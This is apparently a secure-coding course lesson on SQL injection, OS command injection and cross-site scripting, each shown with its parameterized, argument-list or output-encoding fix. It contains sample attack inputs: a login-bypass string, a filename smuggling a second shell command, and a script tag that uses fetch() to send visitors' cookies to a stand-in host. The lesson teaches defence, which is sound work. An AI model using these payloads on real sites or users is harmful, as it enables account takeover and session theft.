---
title: Injection and XSS
module: 4
position: 2
minutes: 40
objectives:
  - "Explain the common cause of injection flaws: data treated as code"
  - Recognise and prevent SQL injection and OS command injection
  - Explain stored and reflected cross-site scripting (XSS) and what an attacker can do with it
  - Prevent XSS with output encoding, safe DOM methods and a Content Security Policy
skills: [application-security]
sources:
  - title: "OWASP SQL Injection Prevention Cheat Sheet"
    url: https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
  - title: "OWASP OS Command Injection Defense Cheat Sheet"
    url: https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html
  - title: "OWASP Cross Site Scripting Prevention Cheat Sheet"
    url: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
  - title: "MDN: Content Security Policy (CSP)"
    url: https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP
---

## Why this matters

**Injection** has been on every OWASP Top 10 since the first one. It covers a family of flaws with one root cause: a program builds **code** (an SQL query, a shell command, a web page) by gluing in **data** from a user, and the user supplies data that the program then runs as code. Once you see that pattern, you can spot it, and prevent it, in any language.

> [!WARNING]
> Try these techniques only in the examples here and on applications you own or are explicitly allowed to test, such as deliberately vulnerable practice apps like OWASP Juice Shop running on your own computer.

## SQL injection

You met SQL injection in the SQL course. Here's the classic login bypass. The attacker types `admin' --` as the user name:

```python
import sqlite3

conn = sqlite3.connect(":memory:")
conn.execute("CREATE TABLE users (name TEXT, password_hash TEXT, role TEXT)")
conn.execute("INSERT INTO users VALUES ('admin', 'x9f...', 'admin'), ('anna', 'b71...', 'student')")

name = "admin' --"                       # typed into the login form by an attacker
password_hash = "anything"

unsafe = f"SELECT name, role FROM users WHERE name = '{name}' AND password_hash = '{password_hash}'"
print(unsafe)
print("Unsafe:", conn.execute(unsafe).fetchall())

safe = conn.execute(
    "SELECT name, role FROM users WHERE name = ? AND password_hash = ?", (name, password_hash)
).fetchall()
print("Safe:  ", safe)
```

```text
SELECT name, role FROM users WHERE name = 'admin' --' AND password_hash = 'anything'
Unsafe: [('admin', 'admin')]
Safe:   []
```

The quote ends the name early, and `--` starts an SQL comment, so the password check is simply cut off. The attacker is "logged in" as admin. With parameters, the whole input is just a strange user name that doesn't exist.

**Prevention:** parameterized queries (or an ORM that uses them) everywhere; least privilege for the database account; never show database error messages to users.

## OS command injection

The same mistake with the operating system's shell. A web app lists a file the user names (this example needs Linux or macOS):

```python
import subprocess

filename = "report.txt; echo INJECTED: this command was run too"   # from a web form

print("Unsafe:")
subprocess.run(f"ls {filename}", shell=True)

print("Safe:")
subprocess.run(["ls", filename])
```

```text
Unsafe:
ls: cannot access 'report.txt': No such file or directory
INJECTED: this command was run too
Safe:
ls: cannot access 'report.txt; echo INJECTED: this command was run too': No such file or directory
```

With `shell=True`, the shell treats `;` as "now run another command". An attacker would put something far worse than `echo` there. Passing a **list** of arguments runs `ls` directly, with the whole input as one file name.

**Prevention:** avoid calling the shell at all (use a library function instead: to list files, use Python's `pathlib`); if you must run a program, pass arguments as a list and never use `shell=True` with user input; validate input against an allowlist.

## Cross-site scripting (XSS)

XSS is injection into **web pages**. If a site puts user input into HTML without encoding it, an attacker can add their own JavaScript, which then runs in **other users' browsers**, on the trusted site, with access to everything the page can do.

Imagine a blog that shows readers' comments. An attacker posts this comment:

```python
import html

comment = "<script>fetch('https://evil.example/?c=' + document.cookie)</script>"

unsafe_page = f"<p class='comment'>{comment}</p>"
safe_page = f"<p class='comment'>{html.escape(comment)}</p>"

print(unsafe_page)
print(safe_page)
```

```text
<p class='comment'><script>fetch('https://evil.example/?c=' + document.cookie)</script></p>
<p class='comment'>&lt;script&gt;fetch(&#x27;https://evil.example/?c=&#x27; + document.cookie)&lt;/script&gt;</p>
```

In the unsafe page, every visitor's browser **runs** the script, which here sends their cookies (possibly including their login session) to the attacker. In the safe page, `html.escape` turns `<`, `>`, `&` and quotes into **HTML entities**, so the browser just displays the text.

Types of XSS:

| Type | Where the script comes from | Example |
| --- | --- | --- |
| **Stored** | Saved in the database and shown to everyone | The comment above |
| **Reflected** | Sent in a link and echoed back in the response | `https://shop.example/search?q=<script>...</script>` in a phishing email |
| **DOM-based** | JavaScript in the page inserts untrusted data into the page itself | `element.innerHTML = location.hash` |

What attackers do with XSS: steal sessions, perform actions as the victim (change their email, make purchases), show fake login forms on the real site, or spread the script further.

### Preventing XSS

1. **Encode output** for the place it goes. Modern template engines (Jinja2, Django templates, React, Vue) **escape by default**: keep it that way and be very careful with features that turn it off (`|safe`, `dangerouslySetInnerHTML`, `v-html`).
2. **In JavaScript, use safe DOM methods** (Web Foundations course): `element.textContent = userText` displays text; `element.innerHTML = userText` runs HTML.
3. **Sanitise** when you really need users to submit HTML (a rich-text editor), with a well-maintained library such as DOMPurify, not your own filter.
4. **Content Security Policy (CSP):** an HTTP header that tells the browser which scripts may run, for example `Content-Security-Policy: script-src 'self'`. Injected inline scripts are then blocked: a strong second layer.
5. **Protect cookies:** mark session cookies `HttpOnly` (JavaScript can't read them), `Secure` (HTTPS only) and `SameSite`.

> [!TIP]
> Filtering out the word "script" doesn't work: there are countless other ways to run JavaScript in HTML, such as `<img src=x onerror=...>`. Encode output in the right context instead of trying to block "bad" input.

## The general rule

| Flaw | Code being built | Fix |
| --- | --- | --- |
| SQL injection | SQL query | Parameters |
| Command injection | Shell command | Argument lists, no shell |
| XSS | HTML and JavaScript | Context-aware output encoding, safe DOM methods, CSP |

Keep data and code separate, and let the library do the separating. **Input validation** (checking that input is the expected type, length and format, next lesson) is a valuable extra layer, but never the only defence.

## Try it

1. In the SQL example, what does the attacker type to log in as `anna`? Run it to check, then explain why the safe version doesn't fall for it.
2. Rewrite the command injection example so it doesn't call `ls` at all, using `pathlib.Path(filename).exists()`.
3. Run the XSS example and save the unsafe output in an `.html` file with a harmless payload instead, such as `<script>alert('XSS')</script>`. Open it in a browser. Then do the same with the safe output.
4. In a page of your own from the Web Foundations course, show a value from an input field once with `innerHTML` and once with `textContent`. Type `<b>bold</b>` into it. What's the difference?
5. Which kind of XSS is a malicious search link sent in an email?

## Summary

- Injection happens when user data is glued into code and runs as code.
- SQL injection: use parameterized queries. Command injection: avoid the shell, pass argument lists.
- XSS runs attacker JavaScript in other users' browsers: stored, reflected or DOM-based.
- Prevent XSS with output encoding (auto-escaping templates), `textContent`, sanitising libraries for rich HTML, CSP and protected cookies.
- Validation helps, but separating data from code is the real fix.

## Key terms

- **Injection:** A flaw where untrusted data is interpreted as code or commands.
- **SQL injection:** Injection into a database query.
- **Command injection:** Injection into an operating system command.
- **Cross-site scripting (XSS):** Injection of scripts into web pages viewed by other users.
- **Output encoding:** Converting special characters so they're displayed as text, not interpreted.
- **Content Security Policy:** An HTTP header that restricts which scripts and resources a page may load.
